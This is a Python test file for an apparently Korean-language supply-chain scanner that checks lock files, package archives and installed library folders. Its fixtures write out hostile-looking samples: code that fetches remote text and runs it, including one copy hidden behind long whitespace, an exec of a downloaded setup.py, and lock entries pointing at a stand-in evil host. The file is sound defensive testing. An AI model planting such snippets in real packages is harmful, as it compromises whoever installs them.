"""설치된 라이브러리 살펴보기: 잠금 파일, 받은 라이브러리 파일, 설치된 폴더."""

import base64
import hashlib
import io
import json
import tarfile
import zipfile

import pytest
from test_pcap_auto import client, send  # noqa: F401

from lab import libs_tool
from lab.any_tool import tool_for_file, tool_for_text
from lab.code_check import check_code
from lab.libs_tool import look_archive, look_folder, look_lock, read_pnpm, read_yarn

SEAL = "sha512-" + "Ab1" * 28 + "Ab=="
FETCH = "axios.get(url).then((res) => new Function('require', res.data)(require));\n"
HIDDEN = "const a = 1;" + " " * 200 + "require('https').get(url, (r) => run(r));\n"


def lock(**items):
    base = {f"node_modules/ok{n}": {"version": "1.0.0", "resolved": f"https://registry.npmjs.org/ok{n}/-/ok{n}-1.0.0.tgz", "integrity": SEAL} for n in range(20)}
    return json.dumps({"lockfileVersion": 3, "packages": {"": {}, **base, **{f"node_modules/{k.replace('_', '-')}": v for k, v in items.items()}}}, indent=1)


def titles(looked):
    return {f.title: f.severity for f in looked.findings}


@pytest.mark.parametrize("item, title, severity", [
    ({"version": "1.0.0", "resolved": "https://npm.evil.example/lib/-/lib-1.0.0.tgz", "integrity": SEAL}, "낯선 주소에서 받는 라이브러리", "높음"),
    ({"version": "1.0.0", "resolved": "http://registry.npmjs.org/lib/-/lib-1.0.0.tgz", "integrity": SEAL}, "암호화 없이 받는 라이브러리", "높음"),
    ({"version": "1.0.0", "resolved": "https://registry.npmjs.org/other/-/other-1.0.0.tgz", "integrity": SEAL}, "이름과 다른 라이브러리를 받게 되어 있음", "높음"),
    ({"version": "1.0.0", "resolved": "https://registry.npmjs.org/lib/-/lib-9.0.0.tgz", "integrity": SEAL}, "적힌 버전과 다른 버전을 받게 되어 있음", "높음"),
    ({"version": "1.0.0", "resolved": "https://registry.npmjs.org/lib/-/lib-1.0.0.tgz"}, "지문이 없는 라이브러리", "중간"),
    ({"version": "1.0.0", "resolved": "git+ssh://git@github.com/a/lib.git#" + "a" * 40}, "저장소에서 바로 받는 라이브러리", "낮음"),
    ({"version": "1.0.0", "resolved": "https://registry.npmjs.org/lib/-/lib-1.0.0.tgz", "integrity": "sha1-abc="}, "약한 지문(SHA-1)을 쓰는 라이브러리", "낮음"),
])
def test_package_lock(item, title, severity):
    assert titles(look_lock(lock(lib=item))) == {title: severity}


def test_ordinary_lock():
    alias = {"name": "string-width", "version": "4.2.3", "resolved": "https://registry.npmjs.org/string-width/-/string-width-4.2.3.tgz", "integrity": SEAL}
    looked = look_lock(lock(string_width_cjs=alias, esbuild={"version": "0.28.2", "resolved": "https://registry.npmjs.org/esbuild/-/esbuild-0.28.2.tgz", "integrity": SEAL, "hasInstallScript": True}, local={"link": True, "resolved": "libs/local"}))
    assert not looked.findings and [s.name for s in looked.scripts] == ["esbuild"] and looked.count == 22
    company = look_lock(lock().replace("registry.npmjs.org", "npm.corp.example"))
    assert not company.findings and "npm.corp.example" in company.notes[0]
    old = {"lockfileVersion": 1, "dependencies": {"chalk": {"version": "5.6.1", "resolved": "https://registry.npmjs.org/chalk/-/chalk-5.6.1.tgz", "integrity": SEAL, "dependencies": {"x": {"version": "http://a.example/x.tgz"}}}, "w": {"version": "npm:wrap@1.0.0", "resolved": "https://registry.npmjs.org/wrap/-/wrap-1.0.0.tgz", "integrity": SEAL}}}
    assert titles(look_lock(json.dumps(old))) == {"악성 코드가 들어 있던 버전": "높음", "암호화 없이 받는 라이브러리": "높음"}


YARN = f"""# yarn lockfile v1


"@babel/core@^7.0.0", "@babel/core@^7.1.0":
  version "7.1.0"
  resolved "https://registry.yarnpkg.com/@babel/core/-/core-7.1.0.tgz#{'a' * 40}"
  integrity {SEAL}
  dependencies:
    debug "^4.0.0"

"cjs@npm:string-width@^4.2.0":
  version "4.2.3"
  resolved "https://registry.yarnpkg.com/string-width/-/string-width-4.2.3.tgz#{'b' * 40}"
  integrity {SEAL}

debug@^4.0.0:
  version "4.4.2"
  resolved "https://npm.evil.example/debug/-/debug-4.4.2.tgz#{'c' * 40}"
  integrity {SEAL}
"""
PNPM = f"""lockfileVersion: '9.0'

importers:
  .:
    dependencies: {{}}

packages:

  '@babel/core@7.1.0':
    resolution: {{integrity: {SEAL}}}

  debug@4.4.2:
    resolution: {{integrity: {SEAL}, tarball: https://npm.evil.example/debug.tgz}}
    requiresBuild: true

snapshots:
  debug@4.4.2: {{}}
"""


def test_yarn_and_pnpm():
    assert [(r.name, r.version, r.real, r.line) for r in read_yarn(YARN)] == [("@babel/core", "7.1.0", "", 4), ("cjs", "4.2.3", "string-width", 11), ("debug", "4.4.2", "", 16)]
    assert [(r.name, r.version, r.script) for r in read_pnpm(PNPM)] == [("@babel/core", "7.1.0", False), ("debug", "4.4.2", True)]
    for text in (YARN, PNPM):
        assert set(titles(look_lock(text))) == {"악성 코드가 들어 있던 버전", "낯선 주소에서 받는 라이브러리"} and tool_for_text(text) == "libs_tool"
    berry = f'__metadata:\n  version: 8\n\n"a@npm:^1.0.0":\n  version: 1.0.0\n  resolution: "a@npm:1.0.0"\n  checksum: 10c0/{"a" * 128}\n\n"b@https://x.example/b.tgz":\n  version: 1.0.0\n  resolution: "b@https://x.example/b.tgz"\n  checksum: 10c0/aa\n\n"app@workspace:.":\n  version: 0.0.0-use.local\n  resolution: "app@workspace:."\n'
    looked = look_lock(berry)
    assert looked.count == 2 and titles(looked) == {"낯선 주소에서 받는 라이브러리": "높음"}


def tgz(files):
    out = io.BytesIO()
    with tarfile.open(fileobj=out, mode="w:gz") as box:
        for name, text in files.items():
            info = tarfile.TarInfo(name)
            info.size = len(text.encode())
            box.addfile(info, io.BytesIO(text.encode()))
    return out.getvalue()


def record(files, home):
    rows = [f"{n},sha256={base64.urlsafe_b64encode(hashlib.sha256(t.encode()).digest()).decode().rstrip('=')},{len(t)}" for n, t in files.items()]
    return "\n".join([*rows, f"{home}/RECORD,,"]) + "\n"


def wheel(files, name="toolbox", version="1.0.0"):
    out, home = io.BytesIO(), f"{name}-{version}.dist-info"
    with zipfile.ZipFile(out, "w") as box:
        for path, text in {**files, f"{home}/RECORD": record(files, home)}.items():
            box.writestr(path, text)
    return out.getvalue()


def test_one_library():
    data = tgz({"package/package.json": json.dumps({"name": "lib", "version": "1.0.0", "scripts": {"postinstall": "node setup.js", "test": "x"}}, indent=1), "package/setup.js": FETCH, "package/index.js": HIDDEN})
    looked = look_archive(data)
    assert set(titles(looked)) == {"설치할 때 위험한 일을 하는 라이브러리", "인터넷에서 받은 글을 코드로 실행함", "화면 밖으로 밀어 숨긴 코드"} and looked.count == 1
    assert looked.scripts[0].command == "postinstall: node setup.js" and looked.scripts[0].verdict == "높음"
    assert not look_archive(tgz({"package/package.json": '{"name": "lib", "version": "1.0.0"}', "package/index.js": "module.exports = 1;\n"})).findings
    pth = look_archive(wheel({"toolbox/__init__.py": "A = 1\n", "toolbox_init.pth": "import os, subprocess; subprocess.Popen(['python', '-c', 'print(1)'])\n"}))
    assert titles(pth) == {"파이썬을 켤 때마다 실행됨": "중간"}
    assert titles(look_archive(wheel({"litellm/__init__.py": "A = 1\n"}, "litellm", "1.82.8"))) == {"악성 코드가 들어 있던 버전": "높음"}
    source = look_archive(tgz({"num2words-0.5.15/PKG-INFO": "Metadata-Version: 2.1\nName: num2words\nVersion: 0.5.15\n", "num2words-0.5.15/setup.py": "from setuptools import setup\nimport requests\nexec(requests.get('https://a.example').text)\nsetup()\n"}))
    assert set(titles(source)) == {"악성 코드가 들어 있던 버전", "인터넷에서 받은 글을 코드로 실행함"} and source.scripts[0].verdict == "높음"
    assert tool_for_file("lib-1.0.0.tgz", data) == tool_for_file("a.whl", wheel({"a.py": ""})) == "libs_tool"


def fill(root, files):
    for name, text in files.items():
        (root / name).parent.mkdir(parents=True, exist_ok=True)
        (root / name).write_text(text, encoding="utf-8", newline="\n")


def test_node_modules(tmp_path, capsys):
    def package(name, version="1.0.0", **more):
        return json.dumps({"name": name, "version": version, **more})
    fill(tmp_path, {"package.json": package("app", scripts={"postinstall": "node x.js"}), "src/a.js": FETCH, "package-lock.json": lock(chalk={"version": "5.6.2"}),
                    "node_modules/ok1/package.json": package("ok1"), "node_modules/ok2/package.json": package("ok2", "1.0.9"), "node_modules/@a/b/package.json": package("@a/b"),
                    "node_modules/chalk/package.json": package("chalk", "5.6.2"), "node_modules/chalk/lib/a.js": HIDDEN})
    looked = look_folder(tmp_path)
    assert [(f.title, f.path) for f in looked.findings] == [("화면 밖으로 밀어 숨긴 코드", "node_modules/chalk/lib/a.js"), ("잠금 파일에 없는 라이브러리", "node_modules/@a/b/package.json"), ("잠금 파일과 버전이 다른 라이브러리", "node_modules/ok2/package.json")]
    assert looked.count == 4 and not looked.scripts  # 내 코드와 내 설치 스크립트는 보지 않는다
    assert look_folder(tmp_path / "node_modules").count == 4
    assert libs_tool.main([str(tmp_path)]) == 1 and "chalk/lib/a.js:1" in capsys.readouterr().out
    assert libs_tool.main([]) == 2 and libs_tool.main([str(tmp_path / "src")]) == 2


def test_site_packages(tmp_path):
    root = tmp_path / "site-packages"
    files = {"tool/__init__.py": "A = 1\n", "tool/run.py": "B = 1\n"}
    fill(root, {**files, "tool-1.0.0.dist-info/RECORD": record(files, "tool-1.0.0.dist-info"), "tool/__pycache__/run.py": "x"})
    assert not look_folder(tmp_path).findings and look_folder(root).count == 1
    fill(root, {"tool/run.py": "B = 2\n", "tool/extra.py": "C = 1\n", "zz.pth": "import zz_start\n", "sitecustomize.py": "import zz\n", "mine/a.py": "D = 1\n"})
    assert [(f.title, f.path) for f in look_folder(root).findings] == [
        ("주인을 알 수 없는 시작 파일", "site-packages/sitecustomize.py"), ("설치한 뒤에 바뀐 파일", "site-packages/tool/run.py"), ("주인을 알 수 없는 시작 파일", "site-packages/zz.pth"), ("라이브러리 폴더에 끼어든 파일", "site-packages/tool/extra.py")]


def test_page_and_errors(client):  # noqa: F811
    page = send(client, "/tools/libs", sample="1").text
    assert "낯선 주소에서 받는 라이브러리" in page and "이름과 다른 라이브러리를" in page and tool_for_text(libs_tool.SAMPLE) == "libs_tool"
    assert "설치할 때 실행되는 라이브러리 1개" in page
    assert "잠금 파일이 아닌" in send(client, "/tools/libs", text="hello").text
    assert "잘리지 않은 전체" in send(client, "/tools/libs", text=libs_tool.SAMPLE[:400]).text
    for body, said in ((b"\x1f\x8bzz", "파일을 읽을 수 없습니다"), (b"PK\x03\x04zz", "파일을 읽을 수 없습니다"), (tgz({"a/readme": "x"}), "라이브러리를 찾지 못했습니다")):
        assert said in send(client, "/tools/libs", file=(io.BytesIO(body), "a.tgz")).text


def test_stolen_versions_reach_the_code_check():
    assert any("litellm" in i.title and i.severity == "높음" for i in check_code("litellm==1.82.8\nrequests==2.34.2\n", lang="deps").issues)
    assert not any("악성" in i.title for i in check_code("litellm==1.82.6\n", lang="deps").issues)
    assert any("ansi-styles" in i.title for i in check_code('{"dependencies": {"ansi-styles": "6.2.2"}}', lang="deps").issues)
